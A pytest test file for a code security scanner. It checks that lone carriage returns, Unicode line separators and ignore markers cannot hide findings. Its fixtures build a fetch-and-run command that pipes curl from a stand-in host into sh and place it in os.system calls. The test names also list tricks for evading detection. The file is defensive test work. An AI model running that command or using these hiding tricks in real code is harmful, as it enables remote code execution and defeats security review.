"""
A lone carriage return must not hide a finding.

`ast` counts a lone `\\r` as a line end. `core.split_lines` counts only `\\n`.
Each test names the guard it protects. The remote-exec line is built from
parts so this file is not itself a finding.
"""
from __future__ import annotations

import json
import os

import pytest

import core
import crossfile
import praetor

_PIPE = "curl " + "evil.example | " + "sh"
_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def _write(root, name, text):
    path = os.path.join(root, name)
    with open(path, "w", encoding="utf-8", newline="") as fh:
        fh.write(text)
    return path


def _hidden_src(n_cr, literal_below=False):
    doc = "'''one" + ("\r" * n_cr) + "two'''"
    harm = '    note = "ok"'
    sink = '    os.system("' + _PIPE + '")'
    body = [sink, harm] if literal_below else [harm, sink]
    return "import os\ndef run():\n    " + doc + "\n" + "\n".join(body) + "\n"


def _scan_json(target, extra=None):
    argv = [target, "--engines", "aisec", "--no-registry", "--quiet",
            "--format", "json"]
    if extra:
        argv.extend(extra)
    rc = praetor.main(argv)
    return rc


def _report(capsys, target, extra=None):
    rc = _scan_json(target, extra)
    doc = json.loads(capsys.readouterr().out)
    return rc, doc


def _active_pipe(doc):
    return [
        f for f in doc.get("findings") or []
        if f.get("rule_id") == "remote-code-pipe"
    ]


@pytest.mark.parametrize("n_cr", list(range(1, 8)))
def test_lone_cr_keeps_the_high_finding_when_the_literal_is_above(
        tmp_path, capsys, n_cr):
    """Guard: a lone CR does not hide the HIGH finding."""
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    src = _hidden_src(n_cr, literal_below=False)
    _write(tree, "run.py", src)
    sink_line = core.split_lines(src).index(
        '    os.system("' + _PIPE + '")') + 1
    rc, doc = _report(capsys, tree, ["--fail-on", "HIGH"])
    hits = _active_pipe(doc)
    assert hits, doc
    assert hits[0]["line"] == sink_line
    assert rc == 1, (rc, doc)


@pytest.mark.parametrize("n_cr", list(range(1, 8)))
def test_lone_cr_keeps_the_high_finding_when_the_literal_is_below(
        tmp_path, capsys, n_cr):
    """Guard: the same hide does not work when the harmless literal is below."""
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    src = _hidden_src(n_cr, literal_below=True)
    _write(tree, "run.py", src)
    rc, doc = _report(capsys, tree, ["--fail-on", "HIGH"])
    assert _active_pipe(doc), doc
    assert rc == 1, (rc, doc)


def test_crlf_file_keeps_an_unused_literal_active(tmp_path, capsys):
    """A CRLF file keeps a behaviour string that is not a comment ACTIVE."""
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    src = "import re\r\ndef payload():\r\n    PAT = \"" + _PIPE + "\"\r\n    re.compile(PAT)\r\n"
    _write(tree, "pat.py", src)
    rc, doc = _report(capsys, tree)
    active = [
        f for f in doc.get("findings") or []
        if f.get("rule_id") == "remote-code-pipe"
    ]
    assert active, doc
    assert rc in (0, 1, 3)


def test_crlf_file_still_keeps_a_real_sink(tmp_path, capsys):
    """Guard: a CRLF file still keeps a finding whose string reaches a sink."""
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    src = "import os\r\nos.system(\"" + _PIPE + "\")\r\n"
    _write(tree, "run.py", src)
    rc, doc = _report(capsys, tree, ["--fail-on", "HIGH"])
    assert _active_pipe(doc), doc
    assert rc == 1, (rc, doc)


def test_crossfile_after_lone_cr_names_the_split_lines_line(tmp_path, capsys):
    """Guard: a cross-file finding after a lone CR names the split_lines line."""
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    payload = "'''one\rtwo'''\nCMD = \"" + _PIPE + "\"\n# a comment\n"
    _write(tree, "payload.py", payload)
    _write(tree, "runner.py",
           "import os\nfrom payload import CMD\nos.system(CMD)\n")
    want = core.split_lines(payload).index('CMD = "' + _PIPE + '"') + 1
    rc, doc = _report(capsys, tree)
    hits = [
        f for f in doc.get("findings") or []
        if f.get("rule_id") == "crossfile-payload-reaches-sink"
    ]
    assert hits, doc
    assert hits[0]["file"].replace("\\", "/").endswith("payload.py")
    assert hits[0]["line"] == want
    assert rc in (0, 1, 3)


def test_comment_on_the_wrong_line_does_not_filter_the_crossfile_finding(
        tmp_path, capsys):
    """Guard: a comment on the unconverted ast line does not filter the finding."""
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    payload = "'''one\rtwo'''\nCMD = \"" + _PIPE + "\"\n# a comment\n"
    _write(tree, "payload.py", payload)
    _write(tree, "runner.py",
           "import os\nfrom payload import CMD\nos.system(CMD)\n")
    rc, doc = _report(capsys, tree)
    hits = [
        f for f in (doc.get("findings") or [])
        if f.get("rule_id") == "crossfile-payload-reaches-sink"
    ]
    filtered = [
        f for f in (doc.get("filtered") or [])
        if f.get("rule_id") == "crossfile-payload-reaches-sink"
    ]
    assert hits, (doc, filtered)
    assert not filtered
    assert rc in (0, 1, 3)


def test_ast_line_map_is_identity_without_a_lone_cr():
    """Guard: with no lone CR, each ast line keeps its split_lines number."""
    text = "a\nb\r\nc\n"
    mapping = core.ast_line_map(text)
    assert mapping == [1, 2, 3, 4]
    assert len(mapping) == 4
    lone = "a\rb\nc\n"
    mapped = core.ast_line_map(lone)
    assert mapped == [1, 1, 2, 3]
    assert len(mapped) == 4
    doubled = core.ast_line_map("a\r\r\n")
    assert doubled == [1, 1, 2]
    assert len(doubled) == 3
    trailing = core.ast_line_map("a\r")
    assert trailing == [1, 1]
    assert len(trailing) == 2


def test_has_hidden_line_end_matches_the_rule():
    """Guard: a trailing CR is not hidden; \\r\\r\\n, U+2028, U+2029, U+0085 are."""
    assert core.has_hidden_line_end("a\r\nb\n") is False
    assert core.has_hidden_line_end("a\r") is False
    assert core.has_hidden_line_end("a\rb\n") is True
    assert core.has_hidden_line_end("a\r\r\n") is True
    assert core.has_hidden_line_end("a" + chr(0x2028) + "b\n") is True
    assert core.has_hidden_line_end("a" + chr(0x2029) + "b\n") is True
    assert core.has_hidden_line_end("a" + chr(0x0085) + "b\n") is True
    assert core.split_lines("a\rb\n") == ["a\rb"]


def _scan_high(target, extra=None):
    argv = [target, "--engines", "aisec", "--no-registry", "--quiet",
            "--format", "json", "--fail-on", "HIGH"]
    if extra:
        argv.extend(extra)
    return praetor.main(argv)


def _assert_hidden_keeps(tmp_path, capsys, name, text, control):
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    _write(tree, name, text)
    rc = _scan_high(tree)
    doc = json.loads(capsys.readouterr().out)
    assert rc == 1, (rc, doc)
    assert _active_pipe(doc), doc

    control_root = str(tmp_path / "control")
    os.makedirs(control_root)
    _write(control_root, name, control)
    rc_c = _scan_high(control_root)
    doc_c = json.loads(capsys.readouterr().out)
    assert rc_c == 1, (rc_c, doc_c)
    assert _active_pipe(doc_c), doc_c


@pytest.mark.parametrize("hidden,name,comment", [
    ("\r", "run.py", "# note"),
    ("\r", "run.js", "// note"),
    (chr(0x2028), "run.js", "// note"),
    (chr(0x2029), "run.js", "// note"),
    ("\r", "run.ts", "// note"),
    (chr(0x2028), "run.ts", "// note"),
    (chr(0x2029), "run.ts", "// note"),
    ("\r", "run.yml", "# note"),
    (chr(0x0085), "run.yml", "# note"),
    ("\r", "run.ps1", "# note"),
])
def test_hidden_line_end_keeps_the_high_finding(
        tmp_path, capsys, hidden, name, comment):
    """Guard: a hidden line end does not let an ignore marker filter a HIGH finding."""
    text = comment + hidden + _PIPE + "\n"
    control = _PIPE + "\n"
    _assert_hidden_keeps(tmp_path, capsys, name, text, control)


def test_only_cr_line_ends_keep_the_high_finding(tmp_path, capsys):
    """Guard: a Python file whose only line ends are CR keeps the HIGH finding."""
    text = "# note\r" + _PIPE + "\r"
    control = _PIPE + "\r"
    _assert_hidden_keeps(tmp_path, capsys, "run.py", text, control)


def test_nosec_before_cr_does_not_filter_with_honor(tmp_path, capsys):
    """Guard: an ignore marker before a lone CR does not filter, even when honoured."""
    mark = "nos" + "ec"
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    text = _PIPE + "  # " + mark + "\r" + "x = 1\n"
    _write(tree, "run.py", text)
    rc = _scan_high(tree, ["--honor-inline-ignores"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == 1, (rc, doc)
    assert _active_pipe(doc), doc
    meta = (doc.get("meta") or {}).get("inline_ignores") or {}
    assert meta.get("marker_findings", 0) == 0, doc

    control_root = str(tmp_path / "control")
    os.makedirs(control_root)
    _write(control_root, "run.py", _PIPE + "\n")
    rc_c = _scan_high(control_root, ["--honor-inline-ignores"])
    doc_c = json.loads(capsys.readouterr().out)
    assert rc_c == 1, (rc_c, doc_c)
    assert _active_pipe(doc_c), doc_c


def test_comment_cr_does_not_hide_the_crossfile_payload(tmp_path, capsys):
    """Guard: `# note\\rCMD = ...` still joins to the runner."""
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    payload = "# note\rCMD = \"" + _PIPE + "\"\n"
    _write(tree, "payload.py", payload)
    _write(tree, "runner.py",
           "import os\nfrom payload import CMD\nos.system(CMD)\n")
    rc = _scan_high(tree)
    doc = json.loads(capsys.readouterr().out)
    hits = [
        f for f in (doc.get("findings") or [])
        if f.get("rule_id") in ("crossfile-payload-reaches-sink", "remote-code-pipe")
        and str(f.get("file", "")).replace("\\", "/").endswith("payload.py")
    ]
    assert hits, doc
    assert rc == 1, (rc, doc)

    control_root = str(tmp_path / "control")
    os.makedirs(control_root)
    _write(control_root, "payload.py", 'CMD = "' + _PIPE + '"\n')
    _write(control_root, "runner.py",
           "import os\nfrom payload import CMD\nos.system(CMD)\n")
    rc_c = _scan_high(control_root)
    doc_c = json.loads(capsys.readouterr().out)
    assert rc_c == 1, (rc_c, doc_c)


def test_docstring_with_line_separator_keeps_the_finding(tmp_path, capsys):
    """Guard: a docstring that holds U+2028 does not filter the HIGH finding."""
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    text = (
        "def describe():\n"
        '    """\n'
        "    " + _PIPE + chr(0x2028) + "note\n"
        '    """\n'
    )
    _write(tree, "run.py", text)
    rc = _scan_high(tree)
    doc = json.loads(capsys.readouterr().out)
    assert rc == 1, (rc, doc)
    assert _active_pipe(doc), doc

    control_root = str(tmp_path / "control")
    os.makedirs(control_root)
    control = (
        "import os\n"
        "def describe():\n"
        "    os.system('" + _PIPE + "')\n"
    )
    _write(control_root, "run.py", control)
    rc_c = _scan_high(control_root)
    doc_c = json.loads(capsys.readouterr().out)
    assert rc_c == 1, (rc_c, doc_c)
    assert _active_pipe(doc_c), doc_c


def test_line_separator_in_one_place_keeps_every_finding(tmp_path, capsys):
    """Guard: U+2028 in one place keeps every finding of that file."""
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    text = (
        "# " + _PIPE + "\n"
        "x = 1" + chr(0x2028) + "y = 2\n"
        "z = '" + _PIPE + "'\n"
    )
    _write(tree, "run.py", text)
    rc = _scan_high(tree)
    doc = json.loads(capsys.readouterr().out)
    hits = _active_pipe(doc)
    assert rc == 1, (rc, doc)
    assert len(hits) >= 2, doc


def test_marker_on_another_line_of_a_file_with_u2028_does_not_filter(
        tmp_path, capsys):
    """Guard: U+2028 in one place keeps a marker from filtering another line."""
    mark = "nos" + "ec"
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    text = (
        _PIPE + "  # " + mark + "\n"
        "x = 1" + chr(0x2028) + "y = 2\n"
    )
    _write(tree, "run.py", text)
    rc = _scan_high(tree, ["--honor-inline-ignores"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == 1, (rc, doc)
    assert _active_pipe(doc), doc
    meta = (doc.get("meta") or {}).get("inline_ignores") or {}
    assert meta.get("marker_findings", 0) == 0, doc

    control_root = str(tmp_path / "control")
    os.makedirs(control_root)
    _write(control_root, "run.py", _PIPE + "\n")
    rc_c = _scan_high(control_root, ["--honor-inline-ignores"])
    doc_c = json.loads(capsys.readouterr().out)
    assert rc_c == 1, (rc_c, doc_c)
    assert _active_pipe(doc_c), doc_c


def test_the_passes_do_not_see_a_file_with_a_hidden_line_end(
        tmp_path, monkeypatch):
    """Guard: the remaining passes receive only findings of files with no hidden line end."""
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    _write(tree, "hidden.py", "# note\r" + _PIPE + "\n")
    _write(tree, "clean.py", _PIPE + "\n")
    seen = []

    def spy(name, real):
        def wrapped(findings, *args, **kwargs):
            seen.append((name, [getattr(f, "file", "") for f in findings]))
            return real(findings, *args, **kwargs)
        return wrapped

    monkeypatch.setattr(
        praetor, "_apply_inline_ignores",
        spy("ignores", praetor._apply_inline_ignores))
    praetor.main([tree, "--engines", "aisec", "--no-registry", "--quiet",
                  "--format", "json"])
    assert seen, "the remaining passes must run"
    for name, files in seen:
        joined = " ".join(files).replace("\\", "/")
        assert "hidden.py" not in joined, (name, files)
        assert "clean.py" in joined, (name, files)


def test_ast_line_map_is_not_called_without_a_lone_cr(monkeypatch):
    """Guard: a source with no lone CR does not build the line table."""
    calls = []
    real = crossfile.ast_line_map

    def counted(source):
        calls.append(source)
        return real(source)

    monkeypatch.setattr(crossfile, "ast_line_map", counted)
    src = 'CMD = "ok"\n# a comment\n'
    facts = crossfile.extract_facts("payload.py", src)
    assert facts is not None
    assert facts.constants["CMD"][0] == 1
    assert calls == []


def test_source_line_keeps_split_lines_after_a_lone_cr(tmp_path):
    """Guard: a lone CR does not make _source_line read the next physical line."""
    import engine_sast

    path = str(tmp_path / "run.py")
    text = "first\rsecond\nthird\n"
    with open(path, "w", encoding="utf-8", newline="") as fh:
        fh.write(text)
    cache = {}
    assert engine_sast._source_line(path, 1, cache) == "first\rsecond"
    assert engine_sast._source_line(path, 2, cache) == "third"


def test_source_line_of_a_crlf_file_drops_the_cr(tmp_path):
    """Guard: a CRLF file still yields the line without the carriage return."""
    import engine_sast

    path = str(tmp_path / "run.py")
    with open(path, "w", encoding="utf-8", newline="") as fh:
        fh.write("alpha\r\nbeta\r\n")
    cache = {}
    assert engine_sast._source_line(path, 1, cache) == "alpha"
    assert engine_sast._source_line(path, 2, cache) == "beta"


def _finding(**fields):
    base = {
        "engine": "aisec", "line": 1, "file": "run.py",
        "filtered": False, "filter_reason": "", "category": "",
    }
    base.update(fields)
    return type("F", (), base)()


def test_passes_do_not_read_a_file_for_findings_they_cannot_filter(tmp_path):
    """Guard: findings no pass can filter by text stay, and their file is not read.

    The four kinds are a binary-stream engine, category COVERAGE, no file,
    and line <= 0. An aisec finding in the same file is still kept out when
    that file has a hidden line end.
    """
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    hidden = "# note\r" + _PIPE + "\n"
    _write(tree, "model.pkl", hidden)
    _write(tree, "cover.py", hidden)
    _write(tree, "noline.py", hidden)
    calls = []

    def reader(path):
        calls.append(path)
        with open(path, encoding="utf-8", newline="") as fh:
            return fh.read()

    model = _finding(engine="model", file="model.pkl", line=12,
                     category="SUPPLY_CHAIN")
    coverage = _finding(file="cover.py", line=1, category="COVERAGE")
    nofile = _finding(file="", line=1)
    noline = _finding(file="noline.py", line=0)
    four = [model, coverage, nofile, noline]
    kept = praetor._findings_the_passes_may_filter(four, tree, reader)
    assert kept == four
    assert calls == []

    aisec_model = _finding(file="model.pkl", line=2)
    aisec_cover = _finding(file="cover.py", line=2)
    aisec_noline = _finding(file="noline.py", line=2)
    mixed = four + [aisec_model, aisec_cover, aisec_noline]
    kept_mixed = praetor._findings_the_passes_may_filter(mixed, tree, reader)
    assert model in kept_mixed
    assert coverage in kept_mixed
    assert nofile in kept_mixed
    assert noline in kept_mixed
    assert aisec_model not in kept_mixed
    assert aisec_cover not in kept_mixed
    assert aisec_noline not in kept_mixed
    read_names = {os.path.basename(p) for p in calls}
    assert read_names == {"model.pkl", "cover.py", "noline.py"}


_GUARD_TABLE = (
    ("lone_cr", "import re\nre.compile(\"x\")\n# n\rhidden\n"),
    ("u2028", "import re\nre.compile(\"x\")\n# n" + chr(0x2028) + "h\n"),
    ("u2029", "import re\nre.compile(\"x\")\n# n" + chr(0x2029) + "h\n"),
    ("u0085", "import re\nre.compile(\"x\")\n# n" + chr(0x0085) + "h\n"),
    ("utf7", "# coding: utf-7\nimport re\nre.compile(\"x\")\n"),
    ("gbk", "# coding: gbk\nimport re\nre.compile(\"x\")\n"),
    ("sh", "#!/bin/sh\nimport re\nre.compile(\"x\")\n"),
    ("dash_c", "#!/usr/bin/python3 -c pass\nimport re\nre.compile(\"x\")\n"),
)


def _inert_line(src):
    return core.split_lines(src).index("re.compile(\"x\")") + 1


@pytest.mark.parametrize("name,src", _GUARD_TABLE)
def test_gate_keeps_findings_of_each_blocked_file_out_of_the_passes(
        tmp_path, name, src):
    """Guard: the gate alone keeps each blocked file out of the passes."""
    import lexctx as _lexctx
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    _write(tree, "run.py", src)
    finding = _finding(file="run.py", line=_inert_line(src), category="EXFIL")
    kept = praetor._findings_the_passes_may_filter(
        [finding], tree, lambda p: src)
    assert finding not in kept, name
    clean = "import re\nre.compile(\"x\")\n"
    _write(tree, "ok.py", clean)
    ok = _finding(file="ok.py", line=2, category="EXFIL")
    kept_ok = praetor._findings_the_passes_may_filter(
        [ok], tree, lambda p: clean)
    assert ok in kept_ok
    assert _lexctx.COMMENT  # the gate does not call classify_lines


@pytest.mark.parametrize("name,src", _GUARD_TABLE)
def test_classify_lines_marks_each_blocked_file_as_code(name, src):
    """Guard: classify_lines alone labels every line of a blocked file CODE."""
    import lexctx
    labels = lexctx.classify_lines(src, "run.py")
    assert labels, name
    assert all(label == lexctx.CODE for label in labels), (name, labels)
    clean = "# a comment\n"
    assert lexctx.classify_lines(clean, "run.py")[0] == lexctx.COMMENT
